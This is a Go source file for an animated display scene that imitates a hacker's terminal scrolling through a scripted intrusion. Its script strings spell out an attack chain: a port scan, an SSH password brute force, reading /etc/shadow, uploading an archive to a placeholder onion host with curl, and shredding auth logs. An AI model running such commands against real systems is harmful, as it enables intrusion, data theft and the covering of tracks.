package scene

import (
	"fmt"
	"image"
	"math"
	"strings"

	kit "github.com/databeast/cyberhud/display/modes/attractkit"
)

// Terminal is a green phosphor shell typing out an intrusion, line by line,
// scrolling as it fills.
var Scene = kit.Scene{
	ID: "terminal",
	Palette: kit.Palette{
		BG: kit.RGB(0x020A04), Dim: kit.RGB(0x0E4A22), Mid: kit.RGB(0x2FBF5A), Hi: kit.RGB(0xB8FFC8),
		Accent: kit.RGB(0x80FF9A), Warn: kit.RGB(0xFFB000),
		Glow: kit.RGBA(0x20FF60, 0xA0), GhostL: kit.RGB(0x0A7A2A), GhostR: kit.RGB(0xB0FF90),
	},
	Poster: 0.62,
	Draw:   drawTerminal,
}

type termLine struct {
	kind byte // 'c' typed command, 'o' output, 'w' warning
	text string
}

// termScript is the intrusion. Every line fits 36 glyphs, so a 38-column
// terminal never clips one.
var termScript = []termLine{
	{'c', "nmap -sS 10.27.0.0/24"},
	{'o', "22/tcp   open  ssh"},
	{'o', "443/tcp  open  https"},
	{'o', "8080/tcp open  unknown"},
	{'c', "hydra -l admin -P rockyou.txt"},
	{'w', "[ATTEMPT 4118/9000] ........"},
	{'o', "[22][ssh] login: admin pw: hunter2"},
	{'c', "ssh admin@10.27.0.5"},
	{'o', "Welcome to SENTINEL-OS 4.2"},
	{'c', "sudo -l"},
	{'w', "(ALL) NOPASSWD: ALL"},
	{'c', "cat /etc/shadow | head -3"},
	{'o', "root:$6$9fK..:19250:0:99999"},
	{'c', "tar czf evidence.tgz /var/vault"},
	{'o', "a /var/vault/ghost.bin"},
	{'c', "curl -T evidence.tgz drop.onion"},
	{'o', "100% [=========>] 8.1k/s"},
	{'c', "shred -u /var/log/auth.log"},
	{'w', "TRACE DETECTED // 3 HOPS AWAY"},
	{'c', "kill -9 $(pidof sentinel)"},
	{'o', "connection closed by remote host"},
}

// termCost is how long, in script units, a line takes to appear.
func termCost(l termLine) float64 {
	if l.kind == 'c' {
		return 0.4 + float64(len(l.text))/18
	}
	return 0.25
}

func drawTerminal(c *kit.Canvas) {
	pal := c.Pal
	m := max(2, c.U*3)
	kit.Box(c.Back, image.Rect(c.U, c.U, c.W-c.U, c.H-c.U), c.U, pal.Dim)
	if c.Tiny() {
		drawTerminalBars(c)
		return
	}
	area := image.Rect(m, m, c.W-m, c.H-m)
	t := kit.TypeForCols(38, area.Dx(), max(8, area.Dy()/9))
	step := t.H() + max(1, t.H()/5)
	y := area.Min.Y
	if !c.Small() {
		kit.Text(c.Fore, t, "GHOSTSHELL v2.31 [tty7]", area.Min.X, y, pal.Mid)
		y += step
		kit.Fill(c.Back, image.Rect(area.Min.X, y-t.H()/5, area.Max.X, y-t.H()/5+c.U), pal.Dim)
		y += max(1, t.H()/5)
	}
	foot := area.Max.Y - step
	if c.Small() {
		foot = area.Max.Y
	}
	rows := max(1, (foot-y)/step)

	total := 0.0
	for _, l := range termScript {
		total += termCost(l)
	}
	now := kit.Span(c.P, 0.03, 0.92) * total

	type shown struct {
		line termLine
		text string
	}
	var vis []shown
	cursorOn := false
	at := 0.0
	for _, l := range termScript {
		d := termCost(l)
		if now < at {
			break
		}
		text := l.text
		if now < at+d {
			if l.kind != 'c' {
				break
			}
			text = text[:int(float64(len(text))*(now-at)/d)]
			cursorOn = true
		}
		vis = append(vis, shown{l, text})
		at += d
	}
	if len(vis) > rows {
		vis = vis[len(vis)-rows:]
	}
	for i, s := range vis {
		col, prefix := pal.Mid, "  "
		switch s.line.kind {
		case 'c':
			col, prefix = pal.Hi, "# "
		case 'w':
			col = pal.Warn
		}
		w := kit.Text(c.Fore, t, prefix+s.text, area.Min.X, y+i*step, col)
		last := i == len(vis)-1
		if last && (cursorOn || kit.Blink(c.T, 1.06)) {
			cx := area.Min.X + w
			kit.Fill(c.Fore, image.Rect(cx, y+i*step, cx+t.GlyphW(), y+i*step+t.H()), pal.Hi)
		}
	}
	if !c.Small() {
		pct := int(math.Round(100 * kit.Span(c.P, 0.03, 0.92)))
		bar := strings.Repeat("#", pct*14/100) + strings.Repeat("-", 14-pct*14/100)
		kit.Text(c.Fore, t, fmt.Sprintf("LINK [%s] %3d%%", bar, pct), area.Min.X, foot+max(1, t.H()/5), pal.Mid)
		if kit.Blink(c.T, 0.8) {
			kit.Text(c.Fore, t, "REC", area.Max.X-t.Width(3), foot+max(1, t.H()/5), pal.Warn)
		}
	}
}

// drawTerminalBars stands in for the text on a panel too small to read: rows
// of lit blocks the width of each line, scrolling up as the script runs.
func drawTerminalBars(c *kit.Canvas) {
	n := max(1, c.H/2)
	done := int(kit.Span(c.P, 0.03, 0.92) * float64(len(termScript)))
	for r := 0; r < n; r++ {
		i := done - n + r + 1
		if i < 0 || i >= len(termScript) {
			continue
		}
		w := min(c.W-2, max(1, len(termScript[i].text)*c.W/40))
		col := c.Pal.Mid
		if termScript[i].kind == 'w' {
			col = c.Pal.Warn
		}
		kit.Fill(c.Fore, image.Rect(1, r*2, 1+w, r*2+1), col)
	}
}
